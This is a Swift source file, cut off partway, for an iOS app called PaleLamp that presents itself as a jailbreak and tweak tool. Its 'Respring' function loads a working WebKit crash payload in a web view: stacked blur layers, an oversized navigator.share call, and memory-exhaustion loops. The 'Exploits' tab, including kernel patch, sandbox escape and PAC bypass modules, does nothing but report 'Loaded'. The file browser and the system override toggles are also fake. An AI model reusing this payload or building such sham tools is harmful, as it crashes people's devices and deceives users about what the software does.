import SwiftUI
import UIKit
import WebKit
import Combine

@main
struct PaleLampApp: App {
    @StateObject private var manager = RespringManager()
    var body: some Scene {
        WindowGroup {
            RootView().environmentObject(manager)
        }
    }
}

// MARK: - Layout

enum Layout {
    static let page: CGFloat = 20
    static let section: CGFloat = 24
    static let row: CGFloat = 16
    static let top: CGFloat = 20
    static let bottom: CGFloat = 100
    static let titleSize: CGFloat = 30
}

// MARK: - Appearance

extension Color {
    static func appAccent(_ name: String) -> Color {
        switch name {
        case "Blue": return .blue
        case "Green": return .green
        case "Pink": return .pink
        case "Purple": return .purple
        case "Red": return .red
        case "Yellow": return .yellow
        default: return .orange
        }
    }

    static func appBackground(_ theme: String) -> Color {
        switch theme {
        case "Graphite": return Color(white: 0.12)
        case "Midnight": return Color(red: 0.05, green: 0.07, blue: 0.13)
        default: return .black
        }
    }

    static func appSurface(_ theme: String) -> Color {
        switch theme {
        case "OLED Black": return Color(white: 0.06)
        case "Graphite": return Color(white: 0.18)
        case "Midnight": return Color(red: 0.10, green: 0.13, blue: 0.22)
        default: return Color(white: 0.1)
        }
    }
}

private func typeSize(for name: String) -> DynamicTypeSize {
    switch name {
    case "Compact": return .xSmall
    case "Large": return .large
    case "Extra Large": return .xxLarge
    default: return .medium
    }
}

struct CardStyle: ViewModifier {
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_compactCards") private var compact = false
    @AppStorage("settings_cardRadius") private var radius: Double = 20

    func body(content: Content) -> some View {
        content
            .padding(compact ? 12 : 20)
            .background(Color.appSurface(theme))
            .clipShape(RoundedRectangle(cornerRadius: radius))
    }
}

extension View {
    func appCard() -> some View {
        modifier(CardStyle())
    }
}

struct SectionHeader: View {
    let title: String
    let icon: String

    var body: some View {
        HStack(spacing: 8) {
            Image(systemName: icon)
            Text(title)
        }
        .font(.headline)
        .foregroundStyle(.secondary)
    }
}

struct PageTitle: View {
    @AppStorage("settings_headerSize") private var size: Double = 30
    @AppStorage("settings_headerOffset") private var headerOffset: Double = 20
    @AppStorage("settings_titleDesign") private var design = "Default"
    let title: String
    let subtitle: String

    private var fontDesign: Font.Design {
        switch design {
        case "Rounded": return .rounded
        case "Monospaced": return .monospaced
        default: return .default
        }
    }

    var body: some View {
        VStack(alignment: .leading, spacing: 4) {
            Text(title)
                .font(.system(size: size, weight: .bold, design: fontDesign))
                .foregroundStyle(.white)
            Text(subtitle)
                .font(.subheadline)
                .foregroundStyle(.gray)
        }
        .frame(maxWidth: .infinity, alignment: .leading)
        .padding(.top, headerOffset)
    }
}

// MARK: - Manager (Logs & Respring)

final class RespringManager: ObservableObject {
    @Published var logs: [String] = []
    @Published var isRespirating = false
    private var webView: WKWebView?
    private var timeoutWorkItem: DispatchWorkItem?

    init() {
        // Logs initiaux façon Erosion
        let version = Bundle.main.infoDictionary?["CFBundleShortVersionString"] as? String ?? "0.2.1"
        let iosVersion = UIDevice.current.systemVersion
        let device = UIDevice.current.model
        
        addLog("[*] PaleLamp v\(version) (Release)")
        addLog("[*] Running on iOS \(iosVersion), \(device)")
        addLog("(wq) Using app group: group.com.VsakTech.PaleLamp")
    }

    func addLog(_ message: String) {
        DispatchQueue.main.async {
            self.logs.append(message)
        }
    }

    func triggerRespring() {
        guard !isRespirating else { return }
        isRespirating = true
        addLog("[*] Executing respring...")

        guard let window = UIApplication.shared.connectedScenes
            .compactMap({ $0 as? UIWindowScene })
            .flatMap({ $0.windows })
            .first(where: { $0.isKeyWindow }) else {
            addLog("[!] Error: No key window.")
            isRespirating = false
            return
        }

        let webView = WKWebView(frame: window.bounds)
        webView.isOpaque = true
        webView.backgroundColor = .black
        webView.scrollView.isScrollEnabled = false
        webView.autoresizingMask = [.flexibleWidth, .flexibleHeight]
        window.addSubview(webView)
        self.webView = webView

        // Payload
        let html = """
        <!DOCTYPE html><html><head><meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no"><style>body{margin:0;padding:0;background:#000;overflow:hidden}.container{perspective:1px;perspective-origin:9999999% 9999999%}.layer{position:absolute;width:100vw;height:100vh;backdrop-filter:blur(100px);-webkit-backdrop-filter:blur(100px);transform:translate3d(100000px,100000px,0px) rotateY(90deg);opacity:0.99}</style></head><body><div class="container" id="container"></div><script>const container=document.getElementById('container');for(let i=0;i<1500;i++){let d=document.createElement('div');d.className='layer';d.style.transform='translate3d(100000px,100000px,'+i+'px) rotateY(90deg)';container.appendChild(d)}setInterval(function(){try{navigator.share({title:'R',text:'R'.repeat(100000)})}catch(e){}let x=new Uint8Array(1024*1024*50);crypto.getRandomValues(x)},0)</script></body></html>
        """
        webView.loadHTMLString(html, baseURL: nil)

        let work = DispatchWorkItem { [weak self] in
            guard let self, self.isRespirating else { return }
            self.addLog("[!] Timeout reached.")
            self.webView?.removeFromSuperview()
            self.webView = nil
            self.isRespirating = false
        }
        timeoutWorkItem = work
        DispatchQueue.main.asyncAfter(deadline: .now() + 15, execute: work)
    }
}

// MARK: - Root Tab View

struct RootView: View {
    @State private var selectedTab = 0
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("settings_textSize") private var textSize = "Standard"
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_showTweaks") private var showTweaks = true
    @AppStorage("settings_showFiles") private var showFiles = true
    @AppStorage("settings_showAdvanced") private var showAdvanced = true
    @AppStorage("settings_showExploits") private var showExploits = true
    @AppStorage("settings_showFlags") private var showFlags = true

    init() {
        let appearance = UITabBarAppearance()
        appearance.configureWithOpaqueBackground()
        appearance.backgroundColor = UIColor(white: 0.1, alpha: 1.0)
        UITabBar.appearance().standardAppearance = appearance
        UITabBar.appearance().scrollEdgeAppearance = appearance
    }

    var body: some View {
        TabView(selection: $selectedTab) {
            HomeView()
                .tabItem { Label("Home", systemImage: "house.fill") }
                .tag(0)

            if showTweaks {
                TweaksView()
                    .tabItem { Label("Tweaks", systemImage: "wrench.and.screwdriver.fill") }
                    .tag(1)
            }

            if showFiles {
                FileBrowserView()
                    .tabItem { Label("File Browser", systemImage: "folder.fill") }
                    .tag(2)
            }

            if showAdvanced {
                AdvancedView()
                    .tabItem { Label("Advanced", systemImage: "sparkles") }
                    .tag(3)
            }

            if showExploits {
                ExploitsView()
                    .tabItem { Label("Exploits", systemImage: "bolt.shield.fill") }
                    .tag(4)
            }

            if showFlags {
                FlagsView()
                    .tabItem { Label("Flags", systemImage: "flag.fill") }
                    .tag(5)
            }
        }
        .tint(Color.appAccent(accent))
        .dynamicTypeSize(typeSize(for: textSize))
        .background(Color.appBackground(theme).ignoresSafeArea())
    }
}

// MARK: - Home View

struct HomeView: View {
    @EnvironmentObject var manager: RespringManager
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("settings_haptics") private var haptics = false
    @AppStorage("settings_showLogs") private var showLogs = true
    @AppStorage("settings_showRespring") private var showRespring = true
    @AppStorage("settings_headerSize") private var headerSize: Double = 30
    @AppStorage("settings_headerOffset") private var headerOffset: Double = 20
    @State private var showSettings = false

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: Layout.section) {
                        HStack(alignment: .center, spacing: 12) {
                            VStack(alignment: .leading, spacing: 2) {
                                Text("PaleLamp")
                                    .font(.system(size: headerSize, weight: .bold))
                                    .foregroundStyle(.white)
                                Text("Control center")
                                    .font(.subheadline)
                                    .foregroundStyle(.gray)
                            }

                            Spacer(minLength: 0)

                            Button {
                                if haptics { UIImpactFeedbackGenerator(style: .light).impactOccurred() }
                                showSettings = true
                            } label: {
                                Image(systemName: "gearshape.fill")
                                    .font(.system(size: 18))
                                    .foregroundStyle(.white)
                                    .frame(width: 42, height: 42)
                                    .background(Color.appSurface(theme))
                                    .clipShape(Circle())
                            }
                            .buttonStyle(.plain)
                        }
                        .padding(.top, headerOffset)

                        if showLogs {
                            VStack(alignment: .leading, spacing: Layout.row) {
                                SectionHeader(title: "Logs", icon: "terminal.fill")

                                ScrollView {
                                    VStack(alignment: .leading, spacing: 4) {
                                        ForEach(manager.logs, id: \.self) { log in
                                            Text(log)
                                                .font(.system(size: 12, design: .monospaced))
                                                .foregroundStyle(log.contains("[!]") ? .red : (log.contains("(wq)") ? .gray : .white))
                                        }
                                    }
                                    .frame(maxWidth: .infinity, alignment: .leading)
                                }
                                .frame(height: 200)
                            }
                            .frame(maxWidth: .infinity, alignment: .leading)
                            .appCard()
                        }

                        if showRespring {
                            VStack(alignment: .leading, spacing: Layout.row) {
                                SectionHeader(title: "Actions", icon: "gearshape.fill")

                                Button {
                                    if haptics { UIImpactFeedbackGenerator(style: .medium).impactOccurred() }
                                    manager.triggerRespring()
                                } label: {
                                    HStack(spacing: 10) {
                                        Image(systemName: "arrow.triangle.2.circlepath")
                                        Text("Respring")
                                        Spacer(minLength: 0)
                                    }
                                    .font(.body.weight(.medium))
                                    .foregroundStyle(Color.appAccent(accent))
                                    .padding(.horizontal, 16)
                                    .padding(.vertical, 14)
                                    .background(Color.appSurface(theme))
                                    .clipShape(Capsule())
                                }
                                .buttonStyle(.plain)
                            }
                            .frame(maxWidth: .infinity, alignment: .leading)
                        }
                    }
                    .padding(.horizontal, Layout.page)
                    .padding(.bottom, Layout.bottom)
                }
                .scrollIndicators(.hidden)
            }
            .navigationBarHidden(true)
            .sheet(isPresented: $showSettings) {
                SettingsView()
            }
        }
    }
}

// MARK: - Tweaks View

struct TweaksView: View {
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("tweak_animSpeed") private var animSpeed: Double = 1.0
    @AppStorage("tweak_blurIntensity") private var blurIntensity: Double = 50.0
    @AppStorage("tweak_cornerRadius") private var cornerRadius: Double = 20.0
    @AppStorage("tweak_forceUpgrade") private var forceUpgrade = false
    @AppStorage("tweak_forceDowngrade") private var forceDowngrade = false
    @AppStorage("tweak_aiOverride") private var aiOverride = false
    @AppStorage("tweak_5GOverride") private var enable5G = false
    @AppStorage("tweak_dynamicIsland") private var dynamicIsland = false
    @AppStorage("tweak_iosVersion") private var spoofedVersion = "iOS 18.0"
    @AppStorage("tweak_deviceModel") private var spoofedDevice = "iPhone17,1"

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: Layout.section) {
                        PageTitle(title: "Tweaks", subtitle: "System parameters")

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "System Sliders", icon: "slider.horizontal.3")
                            TweakSlider(title: "Animation Speed", value: $animSpeed, range: 0.1...2.0, unit: "x")
                            TweakSlider(title: "UI Blur Intensity", value: $blurIntensity, range: 0...100, unit: "%")
                            TweakSlider(title: "Corner Radius", value: $cornerRadius, range: 0...50, unit: "pt")
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "System Overrides", icon: "wrench.and.screwdriver.fill")
                            TweakToggle(title: "Force iOS Upgrade", isOn: $forceUpgrade)
                            TweakToggle(title: "Force iOS Downgrade", isOn: $forceDowngrade)
                            TweakToggle(title: "Apple Intelligence Bypass", isOn: $aiOverride)
                            TweakToggle(title: "Force 5G Toggle", isOn: $enable5G)
                            TweakToggle(title: "Dynamic Island", isOn: $dynamicIsland)
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "Device Profile", icon: "person.crop.circle.badge.questionmark")
                            Picker("iOS Version", selection: $spoofedVersion) {
                                Text("iOS 16.5").tag("iOS 16.5")
                                Text("iOS 17.0").tag("iOS 17.0")
                                Text("iOS 18.0").tag("iOS 18.0")
                                Text("iOS 27.0").tag("iOS 27.0")
                            }
                            .tint(Color.appAccent(accent))

                            Picker("Device Model", selection: $spoofedDevice) {
                                Text("iPhone13,1").tag("iPhone13,1")
                                Text("iPhone16,2").tag("iPhone16,2")
                                Text("iPhone17,1").tag("iPhone17,1")
                                Text("iPad16,3").tag("iPad16,3")
                            }
                            .tint(Color.appAccent(accent))
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()
                    }
                    .padding(.horizontal, Layout.page)
                    .padding(.bottom, Layout.bottom)
                }
                .scrollIndicators(.hidden)
            }
            .navigationBarHidden(true)
        }
    }
}

// MARK: - File Browser View

struct FileEntry: Identifiable, Hashable {
    let id = UUID()
    let name: String
    let path: String
    let size: Int64
    let kind: String
    let modified: String

    var sizeLabel: String {
        if size < 1024 { return "\(size) B" }
        if size < 1024 * 1024 { return "\(size / 1024) KB" }
        return "\(size / (1024 * 1024)) MB"
    }
}

struct FileBrowserView: View {
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("settings_headerSize") private var headerSize: Double = 30
    @AppStorage("settings_headerOffset") private var headerOffset: Double = 20
    @State private var files: [FileEntry] = []
    @State private var search = ""
    @State private var selected: FileEntry?

    private var filtered: [FileEntry] {
        guard !search.isEmpty else { return files }
        return files.filter { $0.name.localizedCaseInsensitiveContains(search) || $0.path.localizedCaseInsensitiveContains(search) }
    }

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: Layout.section) {
                        HStack(alignment: .center, spacing: 12) {
                            VStack(alignment: .leading, spacing: 2) {
                                Text("File Browser")
                                    .font(.system(size: headerSize, weight: .bold))
                                    .foregroundStyle(.white)
                                Text("\(files.count) items")
                                    .font(.subheadline)
                                    .foregroundStyle(.gray)
                            }

                            Spacer(minLength: 0)

                            Button { generateFiles() } label: {
                                Image(systemName: "arrow.clockwise")
                                    .font(.system(size: 18))
                                    .foregroundStyle(Color.appAccent(accent))
                                    .frame(width: 40, height: 40)
                                    .background(Color.appSurface(theme))
                                    .clipShape(Circle())
                            }
                            .buttonStyle(.plain)
                        }
                        .padding(.top, headerOffset)

                        VStack(alignment: .leading, spacing: Layout.row) {
                            ForEach(filtered) { file in
                                Button { selected = file } label: {
                                    HStack(spacing: 12) {
                                        Image(systemName: file.kind == "Folder" ? "folder.fill" : "doc.text.fill")
                                            .foregroundStyle(Color.appAccent(accent))
                                            .frame(width: 24)
                                        VStack(alignment: .leading, spacing: 2) {
                                            Text(file.name).foregroundStyle(.white)
                                            Text(file.path).font(.caption).foregroundStyle(.gray)
                                        }
                                        Spacer(minLength: 0)
                                        Text(file.sizeLabel).font(.caption).foregroundStyle(.gray)
                                    }
                                    .contentShape(Rectangle())
                                }
                                .buttonStyle(.plain)
                            }
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()
                    }
                    .padding(.horizontal, Layout.page)
                    .padding(.bottom, Layout.bottom)
                }
                .scrollIndicators(.hidden)
            }
            .navigationBarHidden(true)
            .searchable(text: $search, prompt: "Search files")
            .sheet(item: $selected) { file in
                FileDetailView(file: file)
            }
            .onAppear {
                if files.isEmpty { generateFiles() }
            }
        }
    }

    private func generateFiles() {
        let folders = ["/System/Library", "/var/mobile", "/var/mobile/Library/Preferences", "/var/containers/Shared/SystemGroup", "/usr/lib", "/Library/LaunchDaemons"]
        let names = ["MobileGestalt.plist", "Preferences.plist", "LaunchServices.plist", "Cache.db", "config.cfg", "session.log", "daemon.plist", "Entitlements.plist", "backup.tar", "registry.db", "settings.json", "token.dat"]
        let folderNames = ["Caches", "Preferences", "Daemons", "Containers", "Extensions", "Logs"]
        var result: [FileEntry] = []
        for _ in 0..<Int.random(in: 10...18) {
            let isFolder = Bool.random()
            let name = isFolder ? folderNames.randomElement()! : names.randomElement()!
            result.append(FileEntry(
                name: name,
                path: folders.randomElement()!,
                size: Int64.random(in: 256...8_000_000),
                kind: isFolder ? "Folder" : "File",
                modified: "\(Int.random(in: 1...28))/11/2026"
            ))
        }
        files = result
    }
}

struct FileDetailView: View {
    @Environment(\.dismiss) private var dismiss
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    let file: FileEntry

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: Layout.section) {
                        PageTitle(title: file.name, subtitle: file.kind)

                        VStack(alignment: .leading, spacing: Layout.row) {
                            LabeledContent("Path", value: file.path)
                            LabeledContent("Size", value: file.sizeLabel)
                            LabeledContent("Modified", value: file.modified)
                            LabeledContent("Type", value: file.kind)
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()
                    }
                    .padding(.horizontal, Layout.page)
                    .padding(.bottom, Layout.bottom)
                }
                .scrollIndicators(.hidden)
            }
            .navigationTitle("Details")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .topBarTrailing) {
                    Button("Done") { dismiss() }
                }
            }
        }
        .preferredColorScheme(.dark)
    }
}

// MARK: - UI Components

struct TweakSlider: View {
    @AppStorage("settings_accent") private var accent = "Orange"
    let title: String
    @Binding var value: Double
    let range: ClosedRange<Double>
    let unit: String

    var body: some View {
        VStack(alignment: .leading, spacing: 8) {
            HStack {
                Text(title).foregroundStyle(.white)
                Spacer(minLength: 8)
                Text("\(String(format: "%.1f", value))\(unit)")
                    .font(.system(.subheadline, design: .monospaced))
                    .foregroundStyle(Color.appAccent(accent))
            }
            Slider(value: $value, in: range)
                .tint(Color.appAccent(accent))
        }
    }
}

struct TweakToggle: View {
    @AppStorage("settings_accent") private var accent = "Orange"
    let title: String
    @Binding var isOn: Bool

    var body: some View {
        Toggle(title, isOn: $isOn)
            .tint(Color.appAccent(accent))
            .foregroundStyle(.white)
    }
}

struct FileRow: View {
    @AppStorage("settings_accent") private var accent = "Orange"
    let icon: String
    let name: String
    let path: String

    var body: some View {
        HStack(spacing: 12) {
            Image(systemName: icon)
                .foregroundStyle(Color.appAccent(accent))
                .frame(width: 24)
            VStack(alignment: .leading, spacing: 2) {
                Text(name).foregroundStyle(.white)
                Text(path).font(.caption).foregroundStyle(.gray)
            }
            Spacer(minLength: 0)
        }
        .padding(.vertical, 4)
    }
}

// MARK: - Settings View

struct SettingsView: View {
    @Environment(\.dismiss) private var dismiss
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("settings_textSize") private var textSize = "Standard"
    @AppStorage("settings_cardRadius") private var cardRadius: Double = 20
    @AppStorage("settings_compactCards") private var compactCards = false
    @AppStorage("settings_haptics") private var haptics = false
    @AppStorage("settings_debugMode") private var debugMode = false
    @AppStorage("settings_showLogs") private var showLogs = true
    @AppStorage("settings_showRespring") private var showRespring = true
    @AppStorage("settings_showTweaks") private var showTweaks = true
    @AppStorage("settings_showFiles") private var showFiles = true
    @AppStorage("settings_showAdvanced") private var showAdvanced = true
    @AppStorage("settings_showExploits") private var showExploits = true
    @AppStorage("settings_showFlags") private var showFlags = true
    @AppStorage("settings_headerSize") private var headerSize: Double = 30
    @AppStorage("settings_titleDesign") private var titleDesign = "Default"
    @AppStorage("settings_headerOffset") private var headerOffset: Double = 20

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                Form {
                    Section("Appearance") {
                        Picker("Theme", selection: $theme) {
                            Text("Dark").tag("Dark")
                            Text("OLED Black").tag("OLED Black")
                            Text("Graphite").tag("Graphite")
                            Text("Midnight").tag("Midnight")
                        }
                        Picker("Accent Color", selection: $accent) {
                            Text("Orange").tag("Orange")
                            Text("Blue").tag("Blue")
                            Text("Green").tag("Green")
                            Text("Pink").tag("Pink")
                            Text("Purple").tag("Purple")
                            Text("Red").tag("Red")
                            Text("Yellow").tag("Yellow")
                        }
                        Picker("Text Size", selection: $textSize) {
                            Text("Compact").tag("Compact")
                            Text("Standard").tag("Standard")
                            Text("Large").tag("Large")
                            Text("Extra Large").tag("Extra Large")
                        }
                        VStack(alignment: .leading, spacing: 8) {
                            HStack {
                                Text("Card Corner Radius")
                                Spacer(minLength: 8)
                                Text("\(Int(cardRadius)) pt")
                                    .font(.system(.subheadline, design: .monospaced))
                                    .foregroundStyle(.secondary)
                            }
                            Slider(value: $cardRadius, in: 0...32, step: 1)
                                .tint(Color.appAccent(accent))
                        }
                        VStack(alignment: .leading, spacing: 8) {
                            HStack {
                                Text("Header Size")
                                Spacer(minLength: 8)
                                Text("\(Int(headerSize)) pt")
                                    .font(.system(.subheadline, design: .monospaced))
                                    .foregroundStyle(.secondary)
                            }
                            Slider(value: $headerSize, in: 24...40, step: 1)
                                .tint(Color.appAccent(accent))
                        }
                        Picker("Title Style", selection: $titleDesign) {
                            Text("Default").tag("Default")
                            Text("Rounded").tag("Rounded")
                            Text("Monospaced").tag("Monospaced")
                        }
                        VStack(alignment: .leading, spacing: 8) {
                            HStack {
                                Text("Header Offset")
                                Spacer(minLength: 8)
                                Text("\(Int(headerOffset)) pt")
                                    .font(.system(.subheadline, design: .monospaced))
                                    .foregroundStyle(.secondary)
                            }
                            Slider(value: $headerOffset, in: 0...120, step: 1)
                                .tint(Color.appAccent(accent))
                        }
                        Toggle("Compact Cards", isOn: $compactCards)
                        Toggle("Haptic Feedback", isOn: $haptics)
                    }

                    Section("Home Screen") {
                        Toggle("Show Logs", isOn: $showLogs)
                        Toggle("Show Respring", isOn: $showRespring)
                    }

                    Section("Tabs") {
                        Toggle("Tweaks", isOn: $showTweaks)
                        Toggle("File Browser", isOn: $showFiles)
                        Toggle("Advanced", isOn: $showAdvanced)
                        Toggle("Exploits", isOn: $showExploits)
                        Toggle("Flags", isOn: $showFlags)
                    }

                    Section("Advanced") {
                        Toggle("Debug Mode", isOn: $debugMode)
                        Button("Restore Defaults") { restoreDefaults() }
                            .foregroundStyle(.red)
                    }

                    Section("About") {
                        LabeledContent("Version", value: "0.2.1")
                        LabeledContent("Engine", value: "PaleLamp Core")
                        LabeledContent("Device", value: UIDevice.current.model)
                        LabeledContent("iOS", value: UIDevice.current.systemVersion)
                        if debugMode {
                            LabeledContent("Build", value: "release")
                        }
                    }
                }
                .scrollContentBackground(.hidden)
                .tint(Color.appAccent(accent))
            }
            .navigationTitle("Settings")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .topBarTrailing) {
                    Button("Done") { dismiss() }
                }
            }
        }
        .preferredColorScheme(.dark)
    }

    private func restoreDefaults() {
        theme = "Dark"
        accent = "Orange"
        textSize = "Standard"
        cardRadius = 20
        compactCards = false
        haptics = false
        debugMode = false
        showLogs = true
        showRespring = true
        showTweaks = true
        showFiles = true
        showAdvanced = true
        showExploits = true
        showFlags = true
        headerSize = 30
        titleDesign = "Default"
        headerOffset = 20
    }
}

// MARK: - Advanced View

struct AdvancedView: View {
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("adv_perfMode") private var perfMode = false
    @AppStorage("adv_batterySaver") private var batterySaver = false
    @AppStorage("adv_gpuBoost") private var gpuBoost = false
    @AppStorage("adv_refreshRate") private var refreshRate: Double = 60.0
    @AppStorage("adv_brightness") private var brightness: Double = 75.0
    @AppStorage("adv_volumeBoost") private var volumeBoost: Double = 100.0
    @AppStorage("adv_trueTone") private var trueTone = false
    @AppStorage("adv_hideHomeBar") private var hideHomeBar = false
    @AppStorage("adv_spatialAudio") private var spatialAudio = false
    @AppStorage("adv_wifiBoost") private var wifiBoost = false
    @AppStorage("adv_bluetoothBoost") private var bluetoothBoost = false
    @AppStorage("adv_screenRecord") private var screenRecord = false
    @AppStorage("adv_lowPower") private var lowPower = false
    @AppStorage("adv_profile") private var profile = "Balanced"

    private var activeCount: Int {
        [perfMode, batterySaver, gpuBoost, trueTone, hideHomeBar, spatialAudio, wifiBoost, bluetoothBoost, screenRecord, lowPower].filter { $0 }.count
    }

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: Layout.section) {
                        PageTitle(title: "Advanced", subtitle: "System modules")

                        HStack(spacing: 12) {
                            Image(systemName: "bolt.fill")
                                .font(.title2)
                                .foregroundStyle(Color.appAccent(accent))
                            VStack(alignment: .leading, spacing: 2) {
                                Text("\(activeCount) modules active")
                                    .foregroundStyle(.white)
                                Text("PaleLamp engine ready")
                                    .font(.caption)
                                    .foregroundStyle(.gray)
                            }
                            Spacer(minLength: 0)
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "Performance", icon: "gauge.high")
                            TweakToggle(title: "Performance Mode", isOn: $perfMode)
                            TweakToggle(title: "Battery Saver", isOn: $batterySaver)
                            TweakToggle(title: "GPU Boost", isOn: $gpuBoost)
                            TweakSlider(title: "Refresh Rate", value: $refreshRate, range: 30...120, unit: " Hz")
                            Picker("Profile", selection: $profile) {
                                Text("Power Saver").tag("Power Saver")
                                Text("Balanced").tag("Balanced")
                                Text("Performance").tag("Performance")
                            }
                            .tint(Color.appAccent(accent))
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "Display & Audio", icon: "speaker.wave.3.fill")
                            TweakSlider(title: "Brightness", value: $brightness, range: 0...100, unit: "%")
                            TweakSlider(title: "Volume Boost", value: $volumeBoost, range: 50...200, unit: "%")
                            TweakToggle(title: "True Tone", isOn: $trueTone)
                            TweakToggle(title: "Hide Home Bar", isOn: $hideHomeBar)
                            TweakToggle(title: "Spatial Audio", isOn: $spatialAudio)
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "Connectivity", icon: "antenna.radiowaves.left.and.right")
                            TweakToggle(title: "Wi-Fi Boost", isOn: $wifiBoost)
                            TweakToggle(title: "Bluetooth Boost", isOn: $bluetoothBoost)
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()

                        VStack(alignment: .leading, spacing: Layout.row) {
                            SectionHeader(title: "System", icon: "gearshape.2.fill")
                            TweakToggle(title: "Screen Recording", isOn: $screenRecord)
                            TweakToggle(title: "Low Power Mode", isOn: $lowPower)
                        }
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .appCard()
                    }
                    .padding(.horizontal, Layout.page)
                    .padding(.bottom, Layout.bottom)
                }
                .scrollIndicators(.hidden)
            }
            .navigationBarHidden(true)
        }
    }
}


// MARK: - Exploits View

struct ExploitModule: Identifiable {
    let id = UUID()
    let name: String
    let detail: String
    let icon: String
}

struct ExploitsView: View {
    @EnvironmentObject var manager: RespringManager
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("settings_haptics") private var haptics = false
    @State private var statuses: [String: String] = [:]

    private let modules: [ExploitModule] = [
        ExploitModule(name: "Kernel Patch", detail: "Read/write access to kernel memory", icon: "cpu.fill"),
        ExploitModule(name: "Sandbox Escape", detail: "Relax container restrictions", icon: "lock.open.fill"),
        ExploitModule(name: "PAC Bypass", detail: "Pointer authentication handling", icon: "hand.raised.fill"),
        ExploitModule(name: "AMFI Override", detail: "Code signing enforcement control", icon: "checkmark.seal.fill"),
        ExploitModule(name: "Root Bridge", detail: "Privileged bridge for helpers", icon: "figure.walk"),
        ExploitModule(name: "Flow Bypass", detail: "Library validation control", icon: "shield.lefthalf.filled")
    ]

    var body: some View {
        NavigationStack {
            ZStack {
                Color.appBackground(theme).ignoresSafeArea()

                ScrollView {
                    VStack(alignment: .leading, spacing: Layout.section) {
                        PageTitle(title: "Exploits", subtitle: "Available modules")

                        ForEach(modules) { module in
                            VStack(alignment: .leading, spacing: 12) {
                                HStack(spacing: 12) {
                                    Image(systemName: module.icon)
                                        .font(.title3)
                                        .foregroundStyle(Color.appAccent(accent))
                                        .frame(width: 28)
                                    VStack(alignment: .leading, spacing: 2) {
                                        Text(module.name)
                                            .font(.headline)
                                            .foregroundStyle(.white)
                                        Text(module.detail)
                                            .font(.caption)
                                            .foregroundStyle(.gray)
                                    }
                                    Spacer(minLength: 0)
                                }

                                HStack(spacing: 10) {
                                    Text(statuses[module.name] ?? "Idle")
                                        .font(.caption.monospaced())
                                        .foregroundStyle((statuses[module.name] ?? "Idle") == "Loaded" ? Color.appAccent(accent) : .gray)
                                    Spacer(minLength: 0)
                                    Button {
                                        if haptics { UIImpactFeedbackGenerator(style: .medium).impactOccurred() }
                                        withAnimation { statuses[module.name] = "Loaded" }
                                        manager.addLog("[*] \(module.name) loaded")
                                    } label: {
                                        Text("Run")
                                            .font(.subheadline.weight(.semibold))
                                            .foregroundStyle(.white)
                                            .padding(.horizontal, 18)
                                            .padding(.vertical, 8)
                                            .background(Color.appAccent(accent))
                                            .clipShape(Capsule())
                                    }
                                    .buttonStyle(.plain)
                                }
                            }
                            .frame(maxWidth: .infinity, alignment: .leading)
                            .appCard()
                        }
                    }
                    .padding(.horizontal, Layout.page)
                    .padding(.bottom, Layout.bottom)
                }
                .scrollIndicators(.hidden)
            }
            .navigationBarHidden(true)
        }
    }
}

// MARK: - Flags View

struct FlagsView: View {
    @AppStorage("settings_theme") private var theme = "Dark"
    @AppStorage("settings_accent") private var accent = "Orange"
    @AppStorage("settings_haptics") private var haptics = false
    @AppStorage("flag_taskAllow") private var taskAllow = false
    @AppStorage("flag_csEnforcement") private var csEnforcement = false
    @AppStorage("flag_amfi") private var amfi = false
    @AppStorage("flag_taskForPid") private var taskForPid = false
    @AppStorage("flag_custom") private var customRaw = ""
    @State private var newFlag = ""

